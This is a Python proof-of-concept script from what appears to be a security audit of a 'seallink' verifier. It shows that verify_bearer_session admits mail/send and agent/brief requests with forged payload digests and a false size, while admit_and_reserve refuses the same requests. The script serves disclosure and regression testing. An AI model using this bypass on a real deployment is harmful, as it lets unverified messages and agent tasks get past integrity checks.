"""PoC S3-3 [MEDIUM-HIGH]: verify_bearer_session Omits D20-FIX-23 Raw-Payload Digest & Size Binding on mail/send and agent/brief.

Demonstrates with strict Draft 2020-12 JSON Schema validation (enforce_schemas=True, require_jsonschema=True)
against unmodified commit e28f381:
  - registry/actions.json enables `"allows_bearer_session": true` for BOTH `mail/send` (line 68) and `agent/brief` (line 100).
  - PROFILE-mail-v1 §4.1 (line 87) and PROFILE-agent-v1 §4 (line 50) normatively mandate (MUST) raw-body SHA-256 + exact
    `size_bytes` verification before `mail/send` SMTP submission and raw-brief SHA-256 verification before `agent/brief` launch.
  - `admit_and_reserve` (`seallink_verifier.py:14083-14101`) enforces `raw_body_bytes` and `raw_brief_bytes` fail-closed
    (`None` or mismatched bytes -> REFUSE `INVOKE_CONSTRAINT_FAILED`).
  - `verify_bearer_session` (`seallink_verifier.py:16341-16364, 16553-16563`) neither accepts `raw_body_bytes`/`raw_brief_bytes`
    nor performs ANY payload digest/size check on `mail/send` or `agent/brief`, ADMITTING forged `body_sha256`/under-declared
    `size_bytes` and unverified `brief_sha256` unconditionally!

Includes POSITIVE EXPLOIT ASSERTIONS and NEGATIVE CONTROLS (via `admit_and_reserve`) for both actions.
"""
from __future__ import annotations

import sys
from pathlib import Path
_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

import inspect
from _harness_s3 import (
    CHAIN_SCOPE,
    GENESIS,
    FencedJournal,
    add_name,
    clean_ch,
    h32,
    kp,
    make_chain,
    make_grant_with_anchor,
    make_verifier,
    sl,
)


def main() -> None:
    ch = make_chain(tip_h=750000, now=1770000000)
    k_iss_o, k_iss_g = kp("p3-iss-o"), kp("p3-iss-g")
    k_exec, k_rcpt = kp("p3-exec"), kp("p3-rcpt")
    iss_reg = {"txid": h32("p3-iss-reg"), "vout": 0}
    exec_reg = {"txid": h32("p3-exec-reg"), "vout": 0}
    add_name(ch, "id/p3-exec", exec_reg, k_exec["owner_pol"], {}, first_h=748000, upd_h=748100)

    iss_man = {
        "network": "main",
        "owner": "id/p3-iss",
        "providers": [
            {
                "label": "work",
                "provider": {"name": "id/p3-exec", "owner_policy": k_exec["owner_pol"], "registration": exec_reg},
                "service_type": "mail",
            }
        ],
        "seq": 1,
        "type": "seallink-manifest/1",
    }
    add_name(
        ch,
        "id/p3-iss",
        iss_reg,
        k_iss_o["owner_pol"],
        {"link": {"grant": k_iss_g["xonly"]}, "m": {"h": sl.content_addr(iss_man), "s": 1}},
        first_h=748000,
        upd_h=748200,
    )

    iss_pin = {
        "name": "id/p3-iss",
        "owner_policy": k_iss_o["owner_pol"],
        "registration": iss_reg,
        "role_policy": k_iss_g["role_pol"],
    }
    v = make_verifier()

    # Verify verify_bearer_session signature completely lacks raw_body_bytes and raw_brief_bytes
    bs_params = set(inspect.signature(v.verify_bearer_session).parameters)
    assert "raw_body_bytes" not in bs_params and "raw_brief_bytes" not in bs_params, bs_params

    # =========================================================================
    # CASE 1: mail/send over bearer session (forged body_sha256 + size_bytes="1")
    # =========================================================================
    mail_target = "mailbox:id/p3-iss:work"
    mail_quotas = [{"kind": "seallink/count", "max": "5", "resource": mail_target, "unit": "messages", "window": "term"}]
    mail_exec_cfg = {
        "key": k_exec["xonly"],
        "mailbox_bindings": {mail_target: {"name": "id/p3-iss", "registration": iss_reg}},
        "name": "id/p3-exec",
        "pin": {"name": "id/p3-exec", "owner_policy": k_exec["owner_pol"], "registration": exec_reg},
    }
    g_mail, itx_mail, _ = make_grant_with_anchor(
        ch,
        prefix="p3-mail",
        issuer_pin=iss_pin,
        issuer_grant_k=k_iss_g,
        recipient={"key": k_rcpt["xonly"], "mode": "key"},
        executor={"key": k_exec["xonly"], "name": "id/p3-exec"},
        capabilities=[
            {
                "action": "mail/send",
                "quotas": mail_quotas,
                "target": mail_target,
                "where": {"size_bytes": {"range": ["1", "100"]}},  # issuer caps body at 100 bytes!
            }
        ],
    )
    gid_mail = sl.object_id(g_mail["payload"])

    # Open a real, fully verified bearer session via verify_session_open
    j_mail = FencedJournal(h32("j-p3-mail"), chain_scope=CHAIN_SCOPE)
    so_mail = sl.sign_envelope(
        {
            "executor": {"key": k_exec["xonly"], "name": "id/p3-exec"},
            "exp": ch["now"] + 1800,
            "genesis": GENESIS,
            "iat": ch["now"] - 10,
            "network": "main",
            "nonce": h32("p3-mail-so-n"),
            "op": "open",
            "proof_path": [{"grant_id": gid_mail, "issuance_txid": itx_mail}],
            "quotas": mail_quotas,
            "slot_binding": "slot-mail",
            "type": "seallink-session-open/1",
        },
        [k_rcpt["sk"]],
    )
    open_m = v.verify_session_open(
        so_mail,
        {"grants": [g_mail], "manifests": {"id/p3-iss": iss_man}},
        clean_ch(ch),
        j_mail,
        mail_exec_cfg,
    )
    assert open_m.verdict == "ADMIT", open_m
    tok_mail = open_m.details["bearer_token"]

    # Forged mail/send arguments declaring size_bytes="1" & bogus body_sha256 (mismatching real 5000B payload!)
    forged_mail_args = {
        "body_sha256": h32("fake-body-not-verified"),
        "size_bytes": "1",
        "subject": "Invoice",
        "to": "bob@example.org",
    }
    # POSITIVE EXPLOIT 1: verify_bearer_session ADMITS mail/send with ZERO raw_body_bytes verification!
    res_bs_mail = v.verify_bearer_session(
        tok_mail,
        "slot-mail",
        clean_ch(ch),
        j_mail,
        grant_env=g_mail,
        presented_manifests={"id/p3-iss": iss_man},
        action="mail/send",
        target=mail_target,
        arguments=forged_mail_args,
        executor_cfg=mail_exec_cfg,
    )
    assert res_bs_mail.verdict == "ADMIT", res_bs_mail

    # NEGATIVE CONTROL 1: Identical forged mail/send via admit_and_reserve REFUSES INVOKE_CONSTRAINT_FAILED
    # both when raw_body_bytes is omitted (None) AND when raw_body_bytes mismatches!
    inv_mail = sl.sign_envelope(
        {
            "action": "mail/send",
            "arguments": forged_mail_args,
            "executor": {"key": k_exec["xonly"], "name": "id/p3-exec"},
            "exp": ch["now"] + 600,
            "genesis": GENESIS,
            "iat": ch["now"] - 10,
            "network": "main",
            "nonce": h32("p3-mail-inv-n1"),
            "proof_path": [{"grant_id": gid_mail, "issuance_txid": itx_mail}],
            "target": mail_target,
            "type": "seallink-invocation/1",
        },
        [k_rcpt["sk"]],
    )
    j_mail_neg = FencedJournal(h32("j-p3-mail-neg"), chain_scope=CHAIN_SCOPE)
    res_ar_mail_none = v.admit_and_reserve(
        inv_mail,
        {"grants": [g_mail], "manifests": {"id/p3-iss": iss_man}},
        clean_ch(ch),
        j_mail_neg,
        mail_exec_cfg,
        raw_body_bytes=None,
    )
    assert res_ar_mail_none.verdict == "REFUSE" and res_ar_mail_none.refusal_code == "INVOKE_CONSTRAINT_FAILED", res_ar_mail_none
    res_ar_mail_mismatch = v.admit_and_reserve(
        inv_mail,
        {"grants": [g_mail], "manifests": {"id/p3-iss": iss_man}},
        clean_ch(ch),
        j_mail_neg,
        mail_exec_cfg,
        raw_body_bytes=b"A" * 5000,
    )
    assert res_ar_mail_mismatch.verdict == "REFUSE" and res_ar_mail_mismatch.refusal_code == "INVOKE_CONSTRAINT_FAILED", res_ar_mail_mismatch
    print(
        f"[PASS] S3-3 Case 1 (mail/send): verify_bearer_session ADMITTED forged body_sha256/size_bytes='1' with zero "
        f"raw_body_bytes check (neg control admit_and_reserve: None->{res_ar_mail_none.refusal_code}, 5000B->{res_ar_mail_mismatch.refusal_code})"
    )

    # =========================================================================
    # CASE 2: agent/brief over bearer session (unverified brief_sha256)
    # =========================================================================
    brief_target = "station:id/p3-exec:ws1"
    brief_quotas = [{"kind": "seallink/count", "max": "5", "resource": brief_target, "unit": "starts", "window": "term"}]
    brief_exec_cfg = {
        "key": k_exec["xonly"],
        "name": "id/p3-exec",
        "pin": {"name": "id/p3-exec", "owner_policy": k_exec["owner_pol"], "registration": exec_reg},
        "station_slot_bindings": {
            brief_target: [{"name": "id/p3-iss", "owner_policy": k_iss_o["owner_pol"], "registration": iss_reg}]
        },
    }
    g_brief, itx_brief, _ = make_grant_with_anchor(
        ch,
        prefix="p3-brief",
        issuer_pin=iss_pin,
        issuer_grant_k=k_iss_g,
        recipient={"key": k_rcpt["xonly"], "mode": "key"},
        executor={"key": k_exec["xonly"], "name": "id/p3-exec"},
        capabilities=[{"action": "agent/brief", "quotas": brief_quotas, "target": brief_target}],
    )
    gid_brief = sl.object_id(g_brief["payload"])

    j_brief = FencedJournal(h32("j-p3-brief"), chain_scope=CHAIN_SCOPE)
    so_brief = sl.sign_envelope(
        {
            "executor": {"key": k_exec["xonly"], "name": "id/p3-exec"},
            "exp": ch["now"] + 1800,
            "genesis": GENESIS,
            "iat": ch["now"] - 10,
            "network": "main",
            "nonce": h32("p3-brief-so-n"),
            "op": "open",
            "proof_path": [{"grant_id": gid_brief, "issuance_txid": itx_brief}],
            "quotas": brief_quotas,
            "slot_binding": "slot-brief",
            "type": "seallink-session-open/1",
        },
        [k_rcpt["sk"]],
    )
    open_b = v.verify_session_open(so_brief, {"grants": [g_brief]}, clean_ch(ch), j_brief, brief_exec_cfg)
    assert open_b.verdict == "ADMIT", open_b
    tok_brief = open_b.details["bearer_token"]

    forged_brief_args = {
        "brief_sha256": h32("fake-brief-not-verified"),
        "max_duration_sec": "300",
        "task_id": "task-1",
    }
    # POSITIVE EXPLOIT 2: verify_bearer_session ADMITS agent/brief with ZERO raw_brief_bytes verification!
    res_bs_brief = v.verify_bearer_session(
        tok_brief,
        "slot-brief",
        clean_ch(ch),
        j_brief,
        grant_env=g_brief,
        action="agent/brief",
        target=brief_target,
        arguments=forged_brief_args,
        executor_cfg=brief_exec_cfg,
    )
    assert res_bs_brief.verdict == "ADMIT", res_bs_brief

    # NEGATIVE CONTROL 2: Identical agent/brief via admit_and_reserve REFUSES INVOKE_CONSTRAINT_FAILED when raw_brief_bytes is missing/mismatched!
    inv_brief = sl.sign_envelope(
        {
            "action": "agent/brief",
            "arguments": forged_brief_args,
            "executor": {"key": k_exec["xonly"], "name": "id/p3-exec"},
            "exp": ch["now"] + 600,
            "genesis": GENESIS,
            "iat": ch["now"] - 10,
            "network": "main",
            "nonce": h32("p3-brief-inv-n1"),
            "proof_path": [{"grant_id": gid_brief, "issuance_txid": itx_brief}],
            "target": brief_target,
            "type": "seallink-invocation/1",
        },
        [k_rcpt["sk"]],
    )
    j_brief_neg = FencedJournal(h32("j-p3-brief-neg"), chain_scope=CHAIN_SCOPE)
    res_ar_brief_none = v.admit_and_reserve(
        inv_brief, {"grants": [g_brief]}, clean_ch(ch), j_brief_neg, brief_exec_cfg, raw_brief_bytes=None
    )
    assert res_ar_brief_none.verdict == "REFUSE" and res_ar_brief_none.refusal_code == "INVOKE_CONSTRAINT_FAILED", res_ar_brief_none
    print(
        f"[PASS] S3-3 Case 2 (agent/brief): verify_bearer_session ADMITTED unverified brief_sha256 with zero "
        f"raw_brief_bytes check (neg control admit_and_reserve: None->{res_ar_brief_none.refusal_code})"
    )
    print("ALL S3-3 ASSERTIONS PASSED!")


if __name__ == "__main__":
    main()
